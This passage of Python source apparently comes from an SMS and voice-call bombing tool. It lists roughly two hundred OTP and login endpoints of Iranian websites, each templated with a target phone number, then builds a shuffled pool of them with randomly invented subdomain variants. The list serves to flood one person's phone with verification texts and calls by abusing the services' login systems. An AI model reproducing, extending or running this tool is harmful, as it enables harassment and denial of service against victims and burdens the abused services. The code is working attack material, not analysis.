    _a("Paklean", "https://client.api.paklean.com/user/resendCode", payload={"username": "{phone_zero}"}),
    _a("Daal", "https://daal.co/api/authentication/login-register/method/phone-otp/user-role/customer/verify-request", payload={"phone": "{phone_zero}"}),
    _a("Bimebazar", "https://bimebazar.com/accounts/api/login_sec/", payload={"username": "{phone_zero}"}),
    _a("SafarMarket", "https://safarmarket.com//api/security/v2/user/otp", payload={"phone": "{phone_zero}"}),
    _a("Shad", "https://shadmessenger12.iranlms.ir/", payload={"api_version": "3", "method": "sendCode", "data": {"phone_number": "098{phone}", "send_type": "SMS"}}),
    _a("Emtiaz", "https://web.emtiyaz.app/json/login", data="send=1&cellphone={phone_zero}"),
    _a("Rubika", "https://messengerg2c4.iranlms.ir/", payload={"api_version": "3", "method": "sendCode", "data": {"phone_number": "{phone}", "send_type": "SMS"}}),
    _a("Bama", "https://bama.ir/signin-checkforcellnumber", data="cellNumber={phone_zero}"),
    _a("Snapp Doctor", "https://core.snapp.doctor/Api/Common/v1/sendVerificationCode/{phone}/sms?cCode=+98", "GET"),
    _a("Bitpin", "https://api.bitpin.ir/v1/usr/sub_phone/", payload={"phone": "{phone_zero}"}),
    _a("Achareh", "https://api.achareh.co/v2/accounts/login/", payload={"phone": "98{phone}"}),
    _a("Zigap", "https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp", payload={"phoneNumber": "{phone_full}"}),
    _a("Mootanroo", "https://api.mootanroo.com/api/v3/auth/send-otp", payload={"PhoneNumber": "{phone_zero}"}),
    _a("Tebinja", "https://www.tebinja.com/api/v1/users", payload={"username": "{phone_zero}"}),
    _a("Dosma", "https://app.dosma.ir/api/v1/account/send-otp/", payload={"mobile": "{phone_zero}"}),
    _a("Sibbazar", "https://sandbox.sibbazar.com/api/v1/user/invite", payload={"username": "{phone_zero}"}),
    _a("Pubisha", "https://www.pubisha.com/login/checkCustomerActivation", data="mobile={phone_zero}"),
    _a("Wisgoon", "https://gateway.wisgoon.com/api/v1/auth/login/", payload={"phone": "{phone_zero}"}),
    _a("Tagmond", "https://tagmond.com/phone_number", data="phone_number={phone_zero}"),
    _a("Olgoo", "https://www.olgoobooks.ir/sn/userRegistration/", data={"contactInfo[mobile]": "{phone_zero}"}),
    _a("PakhshShop", "https://www.pakhsh.shop/wp-admin/admin-ajax.php", data="action=digits_check_mob&mobileNo={phone_zero}"),
    _a("Didnegar", "https://www.didnegar.com/wp-admin/admin-ajax.php", data="action=digits_check_mob&mobileNo={phone}"),
    _a("See5", "https://crm.see5.net/api_ajax/sendotp.php", data={"mobile": "{phone_zero}", "action": "sendsms"}),
    _a("DrSaina", "https://www.drsaina.com/RegisterLogin", data="PhoneNumber={phone_zero}"),
    _a("Limome", "https://my.limoome.com/api/auth/login/otp", data={"mobileNumber": "{phone}", "country": "1"}),
    _a("Devsloop", "https://i.devslop.app/app/ifollow/api/otp.php", data="number={phone_zero}&state=number"),
    _a("Ghasedak24", "https://ghasedak24.com/user/ajax_register", data={"username": "{phone_zero}"}),
    _a("Iranketab", "https://www.iranketab.ir/account/register", data={"UserName": "{phone_zero}"}),
    _a("Takfarsh", "https://takfarsh.com/wp-content/themes/bakala/template-parts/send.php", data={"phone_email": "{phone_zero}"}),
    _a("Iranicard", "https://api.iranicard.ir/api/v1/register", data={"mobile": "{phone_zero}"}),
    _a("PubgSell", "https://pubg-sell.ir/loginuser?username={phone_zero}", "GET"),
    _a("Tj8", "https://tj8.ir/auth/register", data={"mobile": "{phone_zero}"}),
    _a("Mashinbank", "https://mashinbank.com/api2/users/check", data={"mobileNumber": "{phone_zero}"}),
    _a("Cinematicket", "https://cinematicket.org/api/v1/users/signup", payload={"phone_number": "{phone_zero}"}),
    _a("Kafegheymat", "https://kafegheymat.com/shop/getLoginSms", data={"phone": "{phone_zero}"}),
    _a("Opco", "https://shop.opco.co.ir/index.php?route=extension/module/login_verify/update_register_code", data={"telephone": "{phone_zero}"}),
    _a("Melix", "https://melix.shop/site/api/v1/user/otp", payload={"mobile": "{phone_zero}"}),
    _a("Safiran", "https://safiran.shop/login", payload={"mobile": "{phone_zero}"}),
    _a("Pirankalaco", "https://pirankalaco.ir/shop/SendPhone.php", data="phone={phone_zero}"),
    _a("Tnovin", "http://shop.tnovin.com/login", data="phone={phone_zero}"),
    _a("Dastakht", "https://dastkhat-isad.ir/api/v1/user/store", payload={"mobile": "{phone}", "countryCode": 98, "device_os": 2}),
    _a("Hamlex", "https://hamlex.ir/register.php", data="phoneNumber={phone_zero}&register="),
    _a("Irwco", "https://irwco.ir/register", data="mobile={phone_zero}"),
    _a("Moshaveran724", "https://moshaveran724.ir/m/pms.php", data="againkey={phone_zero}&cache=false"),
    _a("Sibbank", "https://api.sibbank.ir/v1/auth/login", payload={"phone_number": "{phone_zero}"}),
    _a("Steelalborz", "https://steelalborz.com/wp-admin/admin-ajax.php", data="action=digits_check_mob&mobileNo={phone_zero}"),
    _a("Arshian", "https://api.arshiyan.com/send_code", payload={"country_code": "98", "phone_number": "{phone}"}),
    _a("Topnoor", "https://backend.topnoor.ir/web/v1/user/otp", payload={"mobile": "{phone_zero}"}),
    _a("Alinance", "https://api.alinance.com/user/register/mobile/send/", payload={"phone_number": "{phone_zero}"}),
    _a("Alopeyk Safir", "https://api.alopeyk.com/safir-service/api/v1/login", payload={"phone": "{phone_zero}"}),
    _a("Chaymarket", "https://www.chaymarket.com/wp-admin/admin-ajax.php", data="action=digits_check_mob&mobileNo={phone_zero}"),
    _a("Ehteraman", "https://api.ehteraman.com/api/request/otp", payload={"mobile": "{phone_zero}"}),
    _a("MCI Shop", "https://api-ebcom.mci.ir/services/auth/v1.0/otp", payload={"msisdn": "{phone}"}),
    _a("Hamrahbours", "https://api.hbbs.ir/authentication/SendCode", payload={"MobileNumber": "{phone_zero}"}),
    _a("Homtick", "https://auth.homtick.com/api/V1/User/GetVerifyCode", payload={"mobileOrEmail": "{phone_zero}"}),
    _a("Iranamlaak", "https://api.iranamlaak.net/authenticate/send/otp/to/mobile/via/sms", payload={"AgencyMobile": "{phone_zero}"}),
    _a("Karchidari", "https://api.kcd.app/api/v1/auth/login", payload={"mobile": "{phone_zero}"}),
    _a("Mazoo", "https://mazoocandle.ir/login", payload={"phone": "{phone}"}),
    _a("Paymishe", "https://api.paymishe.com/api/v1/otp/registerOrLogin", payload={"mobile": "{phone_zero}"}),
    _a("Podro", "https://api.pod.ir/api/v1/otp/registerOrLogin", payload={"mobile": "{phone_zero}"}),
    _a("Rayshomar", "https://api.rayshomar.ir/api/Register/RegistrMobile", data="MobileNumber={phone_zero}"),
    _a("Amoomilad", "https://amoomilad.demo-hoonammaharat.ir/api/v1.0/Account/Sendcode", payload={"PhoneNumber": "{phone_zero}"}),
    _a("Bitex24", "https://bitex24.com/api/v1/auth/sendSms?mobile={phone_zero}&dial_code=0", "GET"),
    _a("Candoosms", "https://www.candoosms.com/wp-admin/admin-ajax.php", data="action=send_sms&phone={phone_zero}"),
    _a("Offch", "https://api.offch.com/auth/otp", payload={"username": "{phone_zero}"}),
    _a("Sabziman", "https://sabziman.com/wp-admin/admin-ajax.php", data="action=newphoneexist&phonenumber={phone_zero}"),
    _a("Tajtehran", "https://tajtehran.com/RegisterRequest", data="mobile={phone_zero}&password=mamad1234"),
    _a("Janebi", "https://janebi.com/signin?do", data={"resend": "{phone_zero}"}),
    _a("4hair", "https://4hair.ir/user/login.php", data={"num": "{phone_zero}", "ok": ""}),
    _a("iGame", "https://igame.ir/api/play/otp/send", payload={"phone": "{phone_zero}"}),
    _a("TWsms", "https://twsms.ir/client/register.php", data={"mobile": "{phone_zero}", "agree": "agree", "sendsms": "1"}),
    _a("BaradaranToy", "https://baradarantoy.ir/send_confirm_sms_ajax.php", data={"user_tel": "{phone_zero}"}),
    _a("KavirMotor", "https://kavirmotor.com/sms/send", payload={"phoneNumber": "{phone_zero}"}),
    _a("Chechilas", "https://chechilas.com/user/login", data={"mob": "{phone_zero}"}),
    _a("Searchii", "https://searchii.ir//controler//phone_otp.php", data={"mobile_number": "{phone_zero}", "action": "send_otp", "login": "user"}),
    _a("Badparak", "https://badparak.com/register/request_verification_code", payload={"mobile": "{phone_zero}"}),
    _a("HermesKala", "https://hermeskala.com//login/send_vcode", payload={"mobile_number": "{phone_zero}"}),
    _a("ElinorBoutique", "https://api.elinorboutique.com/v1/customer/register-login", payload={"mobile": "{phone_zero}"}),
    _a("AtlasMode", "https://api.atlasmode.ir/v1/customer/register-login?version=new2", payload={"mobile": "{phone_zero}"}),
    _a("PooshakShoniz", "https://api.pooshakshoniz.com/v1/customer/register-login?version=new1", payload={"mobile": "{phone_zero}"}),
    _a("Ubike", "https://ubike.ir/index.php?route=extension/module/websky_otp/send_code", data={"telephone": "{phone_zero}"}),
    _a("Benedito", "https://api.benedito.ir/v1/customer/register-login?version=new1", payload={"mobile": "{phone_zero}"}),
    _a("Rubeston", "https://www.rubeston.com/api/customers/login-register", payload={"mobile": "{phone_zero}", "step": "1"}),
    _a("PrimaShop", "https://primashop.ir/index.php?route=extension/module/websky_otp/send_code", data={"telephone": "{phone_zero}"}),
    _a("PayaGym", "https://payagym.com/wp-admin/admin-ajax.php", data={"mobile": "{phone_zero}", "action": "kerasno_proform_register_inline_send"}),
    _a("Bartarinha", "https://bartarinha.com/Advertisement/Users/RequestLoginMobile", data={"mobileNo": "{phone_zero}"}),
    _a("ManoShahr", "https://manoshahr.ir/jq.php", data={"mobile": "{phone_zero}", "class_name": "public_login", "function_name": "sendCode"}),
    _a("NalinoCo", "https://www.nalinoco.com/api/customers/login-register", payload={"mobile": "{phone_zero}", "step": "1"}),
    _a("Hiss", "https://hiss.ir/wp-admin/admin-ajax.php", data={"phone_email": "{phone_zero}", "action": "bakala_send_code"}),
    _a("Tahrir-Online", "https://tahrir-online.ir/wp-admin/admin-ajax.php", data={"phone": "{phone_full}", "action": "mobix_send_otp_code"}),
    _a("MartDay", "https://martday.ir/api/customer/member/register/", data={"email": "{phone_zero}", "accept_term": "on"}),
    _a("Paaakar", "https://api.paaakar.com/v1/customer/register-login?version=new1", payload={"mobile": "{phone_zero}"}),
    _a("ElectraStore", "https://electrastore.ir/index.php?route=extension/module/websky_otp/send_code", data={"telephone": "{phone_zero}"}),
    _a("AtrinElec", "https://www.atrinelec.com/ajax/SendSmsVerfiyCode", data={"mobile": "{phone_zero}"}),
    _a("KetabWeb", "https://ketabweb.com/login/?usernameCheck=1", data={"username": "{phone_zero}"}),
    _a("Dastaneman", "https://dastaneman.com/User/SendCode", data={"mobile": "0098{phone}"}),
    _a("80w", "https://80w.ir/wp-admin/admin-ajax.php", data={"login": "{phone_zero}", "action": "logini_first"}),
    _a("NoavarPub", "https://noavarpub.com/logins/login.php", data={"phone": "{phone_zero}", "submit": "123"}),
    _a("HovalVakil", "https://api.hovalvakil.com/api/User/SendConfirmCode?userName={phone}", "GET"),
    _a("DigiGhate", "https://api.digighate.com/v2/public/code?phone={phone}", "GET"),
    _a("AzarbadBook", "https://azarbadbook.ir/ajax/login_j_ajax_ver/", data={"phone": "{phone}"}),
    _a("KanoonBook", "https://www.kanoonbook.ir/store/customer_otp", data={"customer_username": "{phone}", "task": "customer_phone"}),
    _a("CheshmandazKetab", "https://www.cheshmandazketab.ir/Register", data={"phone": "{phone_zero}", "login": "1"}),
    _a("Ketab.ir", "https://sso-service.ketab.ir/api/v2/signup/otp?Mobile={phone_zero}&OtpSmsType=1", "GET"),
    _a("SnappShop", "https://apix.snappshop.co/auth/v1/pre-login", payload={"mobile": "{phone_zero}"}),
    _a("Ketabium", "https://www.ketabium.com/login-register", data={"username": "{phone_zero}"}),
    _a("RiraBook", "https://rirabook.com/loginAth", data={"mobile1": "{phone_zero}", "loginbt1": ""}),
    _a("PashikShoes", "https://api.pashikshoes.com/v1/customer/register-login", payload={"mobile": "{phone_zero}"}),
    _a("ShimaShoes", "https://shimashoes.com/api/customer/member/register/", data={"email": "{phone_zero}"}),
    _a("TamimPishro", "https://www.tamimpishro.com/site/api/v1/user/otp", payload={"mobile": "{phone_zero}"}),
    _a("Fafait", "https://api2.fafait.net/oauth/check-user", payload={"id": "{phone_zero}"}),
    _a("Telewebion", "https://gateway.telewebion.com/shenaseh/api/v2/auth/step-one", payload={"code": "98", "phone": "{phone}", "smsStatus": "default"}),
    _a("Caropex", "https://caropex.com/api/v1/user/login", payload={"mobile": "{phone_zero}"}),
    _a("NovinMedical", "https://novinmedical.com/wp-admin/admin-ajax.php", data={"action": "stm_login_register", "type": "mobile", "input": "{phone_zero}"}),
    _a("HamrahSport", "https://hamrahsport.com/send-otp", data={"cell": "{phone}", "send_otp": "1"}),
    _a("Dalfak", "https://www.dalfak.com/api/auth/sendVerificationCode", payload={"type": 1, "value": "{phone_zero}"}),
    _a("MelliShoes", "https://mellishoes.ir/wp-admin/admin-ajax.php", data={"action": "websima_auth_account_detection", "mobile": "{phone_zero}"}),
    _a("SetShoe", "https://setshoe.ir/wp-admin/admin-ajax.php", data={"action": "stm_login_register", "type": "mobile", "input": "{phone_zero}"}),
    _a("MaxBax", "https://maxbax.com/wp-admin/admin-ajax.php", data={"action": "bakala_send_code", "phone_email": "{phone_zero}"}),
    _a("ParkBag", "https://parkbag.com/fa/Account/RegisterOrLoginByMobileNumber", data={"MobaileNumber": "{phone}"}),
    _a("TelKetab", "https://telketab.com/opt_field/check_secret", data={"identity": "{phone_zero}"}),
    _a("AdinehBook", "https://www.adinehbook.com/gp/flex/sign-in.html", data={"action": "sign", "phone_cell_or_email": "{phone_zero}"}),
    _a("GitaMehr", "https://gitamehr.ir/wp-admin/admin-ajax.php", data={"action": "stm_login_register", "type": "mobile", "input": "{phone_zero}"}),
    _a("SunnyBook", "https://sunnybook.ir/Home/RegisterUser", data={"mobile": "{phone}"}),
    _a("Mahouney", "https://mahouney.com/fa/Account/RegisterOrLoginByMobileNumber", data={"MobaileNumber": "{phone_zero}"}),
    _a("MyRoz", "https://myroz.ir/wp-admin/admin-ajax.php", data={"action": "stm_login_register", "type": "mobile", "input": "{phone_zero}"}),
    _a("Meidane", "https://meidane.com/accounts/login", data={"mobile": "{phone}"}),
    _a("iCkala", "https://ickala.com/", data={"controller": "SendSMS", "fc": "module", "module": "loginbymobile", "SubmitSmsSend": "1", "ajax": "true", "otp_mobile_num": "{phone_zero}"}),
    _a("ElecMarket", "https://elecmarket.ir/wp-admin/admin-ajax.php", data={"action": "stm_login_register", "type": "mobile", "input": "{phone_zero}"}),
    _a("TechSiro", "https://techsiro.com/send-otp", payload={"mobile": "{phone_zero}"}),
    _a("NovinParse", "https://novinparse.com/Page/PageAction.aspx", data={"Action": "SendVerifyCode", "mobile": "{phone_zero}"}),
    _a("TitoMarket", "https://titomarket.com/index.php?route=account/login_verify/verify", data={"telephone": "{phone_zero}"}),
    _a("NikanBike", "https://nikanbike.com/", data={"controller": "authentication", "fc": "module", "module": "iverify", "phone_mobile": "{phone_zero}", "SubmitCheck": ""}),
    _a("Account724", "https://account724.com/wp-admin/admin-ajax.php", data={"action": "stm_login_register", "type": "mobile", "input": "{phone_zero}"}),
    _a("Eaccount", "https://eaccount.ir/api/v1/sessions/login_request", payload={"mobile_phone": "{phone_zero}"}),
    _a("QueenAccessories", "https://queenaccessories.ir/api/v1/sessions/login_request", payload={"mobile_phone": "{phone_zero}"}),
    _a("RastarAccessory", "https://rastaraccessory.ir/api/v1/sessions/login_request", payload={"mobile_phone": "{phone_zero}"}),
    _a("VinaAccessory", "https://vinaaccessory.com/api/v1/sessions/login_request", payload={"mobile_phone": "{phone_zero}"}),
    _a("ChortkehShop", "https://chortkehshop.ir/api/v1/sessions/login_request", payload={"mobile_phone": "{phone_zero}"}),
    _a("PiinkStore", "https://piinkstore.ir/api/v1/sessions/login_request", payload={"mobile_phone": "{phone_zero}"}),
    _a("DreamlandShop", "https://dreamlandshop.ir/api/v1/sessions/login_request", payload={"mobile_phone": "{phone_zero}"}),
    _a("MyDigiPay", "https://app.mydigipay.com/digipay/api/users/send-sms", payload={"cellNumber": "{phone_zero}", "device": {"deviceId": "a16e6255-17c3-431b-b047-3f66d24c286f", "deviceModel": "WEB_BROWSER", "deviceAPI": "WEB_BROWSER", "osName": "WEB"}}),
    _a("FoodCenter", "https://www.foodcenter.ir/account/sabtmobile", data="mobile={phone_zero}"),
    _a("MoboGift", "https://mobogift.com/signin", payload={"username": "{phone_zero}"}),
    _a("IranTic", "https://www.irantic.com/api/login/request", payload={"mobile": "{phone_zero}"}),
    _a("Delino Restaurant", "https://restaurant.delino.com/user/register", payload={"username": "{phone_zero}"}),
    _a("Dadhesab", "https://api.dadhesab.ir/user/entry", payload={"username": "{phone_zero}"}),
    _a("RefahTea", "https://refahtea.ir/wp-admin/admin-ajax.php", data={"mobile": "{phone_zero}"}),
    _a("Snapp Digital", "https://digitalsignup.snapp.ir/oauth/drivers/api/v1/otp", payload={"cellphone": "{phone_zero}"}),
    _a("MamiFood", "https://mamifood.org/Registration.aspx/SendValidationCode", payload={"Phone": "{phone}"}),
    _a("WatchOnline", "https://api.watchonline.shop/api/v1/otp/request", payload={"mobile": "{phone_zero}"}),
    _a("Digify", "https://apollo.digify.shop/graphql", payload={"operationName": "Mutation", "variables": {"content": {"phone_number": "{phone_zero}"}}, "query": "mutation Mutation($content: MerchantRegisterOTPSendContent) { merchantRegister { otpSend(content: $content) __typename } }"}),

    _a("Snapp (Call)", "https://app.snapp.taxi/api/api-passenger-oauth/v2/otp/call", payload={"cellphone": "{phone_full}"}, call=True),
    _a("Snapp V2 (Call)", "https://app.snapp.taxi/api/api-passenger-oauth/v3/call-otp", payload={"cellphone": "{phone}"}, call=True),
    _a("Tap30 (Call)", "https://tap33.me/api/v2/user/call", payload={"credential": {"phoneNumber": "{phone_zero}", "role": "PASSENGER"}, "method": "voice"}, call=True),
    _a("Tapsi (Call)", "https://api.tapsi.ir/api/v2.2/user/voice", payload={"phoneNumber": "{phone_zero}", "role": "PASSENGER"}, call=True),
    _a("Tapsi Driver (Call)", "https://api.tapsi.ir/api/v2.2/user/voice/driver", payload={"phoneNumber": "{phone_zero}", "role": "DRIVER"}, call=True),
    _a("Divar (Call)", "https://api.divar.ir/v5/auth/call-otp", payload={"phone": "{phone}"}, call=True),
    _a("SnappFood (Call)", "https://snappfood.ir/mobile/v2/user/call-otp", payload={"cellphone": "{phone_zero}"}, call=True),
    _a("Alibaba Travel (Call)", "https://ws.alibaba.ir/api/v3/account/mobile/call-otp", payload={"phoneNumber": "{phone_zero}"}, call=True),
    _a("Gap (Call)", "https://core.gap.im/v1/user/resendCode.json", "GET", params={"mobile": "{phone_full}", "type": "IVR"}, call=True),
    _a("GapFilm (Call)", "https://core.gapfilm.ir/api/v3.1/Account/CallLogin", payload={"Username": "{phone}", "Type": 3}, call=True),
    _a("Sheypoor (Call)", "https://www.sheypoor.com/api/v10.0.0/auth/call", data={"username": "{phone_zero}"}, call=True),
    _a("Azki (Call)", "https://www.azki.com/api/vehicleorder/api/customer/register/login-with-vocal-verification-code", "GET", params={"phoneNumber": "{phone_zero}"}, call=True),
    _a("Bimito (Call)", "https://bimito.com/api/core/app/user/send-voice-otp", payload={"phoneNumber": "{phone_zero}"}, call=True),
    _a("DrDr (Call)", "https://drdr.ir/api/registerEnrollment/sendVoiceCode", params={"phoneNumber": "{phone_full}", "userType": "PATIENT"}, call=True),
    _a("MrBilit (Call)", "https://auth.mrbilit.com/api/Token/send/byCall", "GET", params={"mobile": "{phone_zero}"}, call=True),
    _a("MrBilit V2 (Call)", "https://auth.mrbilit.com/api/v2/Token/sendVoice", payload={"mobile": "{phone_zero}", "source": 2}, call=True),
    _a("NovinBook (Call)", "https://novinbook.com/index.php", data={"route": "account/phone", "phone": "{phone_zero}", "call": "yes"}, call=True),
    _a("Paklean (Call)", "https://client.api.paklean.com/user/resendVoiceCode", payload={"username": "{phone_zero}"}, call=True),
    _a("Ragham (Call)", "https://web.raghamapp.com/api/users/code/voice", payload={"phone": "{phone_full}"}, call=True),
    _a("Trip.ir (Call)", "https://gateway.trip.ir/api/Totp/voice", payload={"PhoneNumber": "{phone_zero}"}, call=True),
    _a("Achareh (Call)", "https://api.achareh.co/v2/accounts/login/voice", payload={"phone": "98{phone}"}, call=True),
    _a("Zigap (Call)", "https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp/voice", payload={"phoneNumber": "{phone_full}"}, call=True),
    _a("Mootanroo (Call)", "https://api.mootanroo.com/api/v3/auth/send-voice-otp", payload={"PhoneNumber": "{phone_zero}"}, call=True),
    _a("Tebinja (Call)", "https://www.tebinja.com/api/v1/users/voice-otp", payload={"username": "{phone_zero}"}, call=True),
    _a("Dosma (Call)", "https://app.dosma.ir/api/v1/account/send-voice-otp", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Wisgoon (Call)", "https://gateway.wisgoon.com/api/v1/auth/voice-login", payload={"phone": "{phone_zero}"}, call=True),
    _a("Tagmond (Call)", "https://tagmond.com/call_verification", data="phone_number={phone_zero}", call=True),
    _a("Didnegar (Call)", "https://www.didnegar.com/wp-admin/admin-ajax.php", data="action=digits_check_mob&mobileNo={phone}&digits_otp_method=voice", call=True),
    _a("DrSaina (Call)", "https://www.drsaina.com/RegisterLogin/Call", data="PhoneNumber={phone_zero}&callType=voice", call=True),
    _a("Limome (Call)", "https://my.limoome.com/api/auth/login/voice-otp", data={"mobileNumber": "{phone}", "country": "1", "type": "voice"}, call=True),
    _a("Ghasedak24 (Call)", "https://ghasedak24.com/user/ajax_voice_register", data={"username": "{phone_zero}"}, call=True),
    _a("Iranicard (Call)", "https://api.iranicard.ir/api/v1/register/voice", data={"mobile": "{phone_zero}"}, call=True),
    _a("Mashinbank (Call)", "https://mashinbank.com/api2/users/voice-check", data={"mobileNumber": "{phone_zero}"}, call=True),
    _a("Cinematicket (Call)", "https://cinematicket.org/api/v1/users/signup/voice", payload={"phone_number": "{phone_zero}"}, call=True),
    _a("Melix (Call)", "https://melix.shop/site/api/v1/user/otp/voice", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Dastakht (Call)", "https://dastkhat-isad.ir/api/v1/user/voice-store", payload={"mobile": "{phone}", "countryCode": 98, "device_os": 2}, call=True),
    _a("Sibbank (Call)", "https://api.sibbank.ir/v1/auth/login/voice", payload={"phone_number": "{phone_zero}"}, call=True),
    _a("Topnoor (Call)", "https://backend.topnoor.ir/web/v1/user/otp/voice", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Alinance (Call)", "https://api.alinance.com/user/register/mobile/send/voice", payload={"phone_number": "{phone_zero}"}, call=True),
    _a("Ehteraman (Call)", "https://api.ehteraman.com/api/request/voice-otp", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Hamrahbours (Call)", "https://api.hbbs.ir/authentication/SendVoiceCode", payload={"MobileNumber": "{phone_zero}"}, call=True),
    _a("Homtick (Call)", "https://auth.homtick.com/api/V1/User/GetVoiceVerifyCode", payload={"mobileOrEmail": "{phone_zero}"}, call=True),
    _a("Iranamlaak (Call)", "https://api.iranamlaak.net/authenticate/send/voice/otp", payload={"AgencyMobile": "{phone_zero}"}, call=True),
    _a("Karchidari (Call)", "https://api.kcd.app/api/v1/auth/login/voice", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Paymishe (Call)", "https://api.paymishe.com/api/v1/otp/voice-register", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Podro (Call)", "https://api.pod.ir/api/v1/otp/voice-register", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Rayshomar (Call)", "https://api.rayshomar.ir/api/Register/RegistrMobileVoice", data="MobileNumber={phone_zero}", call=True),
    _a("Offch (Call)", "https://api.offch.com/auth/voice-otp", payload={"username": "{phone_zero}"}, call=True),
    _a("iGame (Call)", "https://igame.ir/api/play/voice-otp/send", payload={"phone": "{phone_zero}"}, call=True),
    _a("KavirMotor (Call)", "https://kavirmotor.com/voice/send", payload={"phoneNumber": "{phone_zero}"}, call=True),
    _a("Badparak (Call)", "https://badparak.com/register/request_voice_verification", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Ubike (Call)", "https://ubike.ir/index.php", data={"route": "extension/module/websky_otp/send_voice", "telephone": "{phone_zero}"}, call=True),
    _a("Bartarinha (Call)", "https://bartarinha.com/Advertisement/Users/RequestVoiceLogin", data={"mobileNo": "{phone_zero}"}, call=True),
    _a("Hiss (Call)", "https://hiss.ir/wp-admin/admin-ajax.php", data={"phone_email": "{phone_zero}", "action": "bakala_send_voice_code"}, call=True),
    _a("Paaakar (Call)", "https://api.paaakar.com/v1/customer/voice-register", payload={"mobile": "{phone_zero}"}, call=True),
    _a("AtrinElec (Call)", "https://www.atrinelec.com/ajax/SendVoiceVerfiyCode", data={"mobile": "{phone_zero}"}, call=True),
    _a("Dastaneman (Call)", "https://dastaneman.com/User/SendVoiceCode", data={"mobile": "0098{phone}"}, call=True),
    _a("HovalVakil (Call)", "https://api.hovalvakil.com/api/User/SendVoiceConfirmCode", "GET", params={"userName": "{phone}"}, call=True),
    _a("DigiGhate (Call)", "https://api.digighate.com/v2/public/voice-code", "GET", params={"phone": "{phone}"}, call=True),
    _a("Ketab.ir (Call)", "https://sso-service.ketab.ir/api/v2/signup/voice-otp", "GET", params={"Mobile": "{phone_zero}", "OtpSmsType": 2}, call=True),
    _a("SnappShop (Call)", "https://apix.snappshop.co/auth/v1/pre-login/voice", payload={"mobile": "{phone_zero}"}, call=True),
    _a("PashikShoes (Call)", "https://api.pashikshoes.com/v1/customer/voice-register", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Fafait (Call)", "https://api2.fafait.net/oauth/voice-check", payload={"id": "{phone_zero}"}, call=True),
    _a("Telewebion (Call)", "https://gateway.telewebion.com/shenaseh/api/v2/auth/voice-step", payload={"code": "98", "phone": "{phone}", "callStatus": "default"}, call=True),
    _a("Caropex (Call)", "https://caropex.com/api/v1/user/voice-login", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Dalfak (Call)", "https://www.dalfak.com/api/auth/sendVoiceVerification", payload={"type": 1, "value": "{phone_zero}"}, call=True),
    _a("ParkBag (Call)", "https://parkbag.com/fa/Account/RegisterOrLoginByVoice", data={"MobaileNumber": "{phone}"}, call=True),
    _a("TelKetab (Call)", "https://telketab.com/opt_field/check_voice_secret", data={"identity": "{phone_zero}"}, call=True),
    _a("Mahouney (Call)", "https://mahouney.com/fa/Account/VoiceRegister", data={"MobaileNumber": "{phone_zero}"}, call=True),
    _a("Meidane (Call)", "https://meidane.com/accounts/voice-login", data={"mobile": "{phone}"}, call=True),
    _a("TechSiro (Call)", "https://techsiro.com/send-voice-otp", payload={"mobile": "{phone_zero}"}, call=True),
    _a("NovinParse (Call)", "https://novinparse.com/Page/PageAction.aspx", data={"Action": "SendVoiceVerifyCode", "mobile": "{phone_zero}"}, call=True),
    _a("TitoMarket (Call)", "https://titomarket.com/index.php", data={"route": "account/login_verify/voice_verify", "telephone": "{phone_zero}"}, call=True),
    _a("NikanBike (Call)", "https://nikanbike.com/", data={"controller": "authentication", "fc": "module", "module": "iverify", "phone_mobile": "{phone_zero}", "voice_call": "1"}, call=True),
    _a("Eaccount (Call)", "https://eaccount.ir/api/v1/sessions/voice_login", payload={"mobile_phone": "{phone_zero}"}, call=True),
    _a("MyDigiPay (Call)", "https://app.mydigipay.com/digipay/api/users/send-voice", payload={"cellNumber": "{phone_zero}"}, call=True),
    _a("FoodCenter (Call)", "https://www.foodcenter.ir/account/voice-sabt", data="mobile={phone_zero}", call=True),
    _a("MoboGift (Call)", "https://mobogift.com/voice-signin", payload={"username": "{phone_zero}"}, call=True),
    _a("IranTic (Call)", "https://www.irantic.com/api/login/voice-request", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Dadhesab (Call)", "https://api.dadhesab.ir/user/voice-entry", payload={"username": "{phone_zero}"}, call=True),
    _a("RefahTea (Call)", "https://refahtea.ir/wp-admin/admin-ajax.php", data={"mobile": "{phone_zero}", "action": "send_voice_otp"}, call=True),
    _a("MamiFood (Call)", "https://mamifood.org/Registration.aspx/SendVoiceValidation", payload={"Phone": "{phone}"}, call=True),
    _a("WatchOnline (Call)", "https://api.watchonline.shop/api/v1/voice-otp/request", payload={"mobile": "{phone_zero}"}, call=True),
    _a("Digify (Call)", "https://apollo.digify.shop/graphql", payload={"operationName": "Mutation", "variables": {"content": {"phone_number": "{phone_zero}", "type": "voice"}}, "query": "mutation { merchantRegister { voiceOtpSend(content: $content) } }"}, call=True),
]

_SUBDOMAINS = ["api", "ws", "core", "gw", "platform", "app", "services", "mobile"]


def _build_pool() -> list[dict]:
    pool, seen = [], set()
    for base in BASE_APIS:
        if base["key"] in seen:
            continue
        seen.add(base["key"])
        pool.append(base)
    for base in list(pool):
        for _ in range(max(0, API_VARIANTS - 1)):
            host = urlsplit(base["url"]).hostname or ""
            clone = dict(base)
            clone["url"] = (base["url"].replace(host, f"{random.choice(_SUBDOMAINS)}.{host}", 1)
                            if host else base["url"])
            clone["key"] = f"{clone['method']}:{zlib.crc32((clone['url'] + str(random.random())).encode()):08x}"
            if clone["key"] in seen:
                continue
            seen.add(clone["key"])
            pool.append(clone)
    random.shuffle(pool)
    return pool


ALL_APIS = _build_pool()
SMS_APIS = [a for a in ALL_APIS if not a["call"]]
CALL_APIS = [a for a in ALL_APIS if a["call"]]

log.info("pool: %s endpoints (%s sms / %s call)", len(ALL_APIS), len(SMS_APIS), len(CALL_APIS))


# ───────────────────────────── موتور ارسال ─────────────────────────────
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
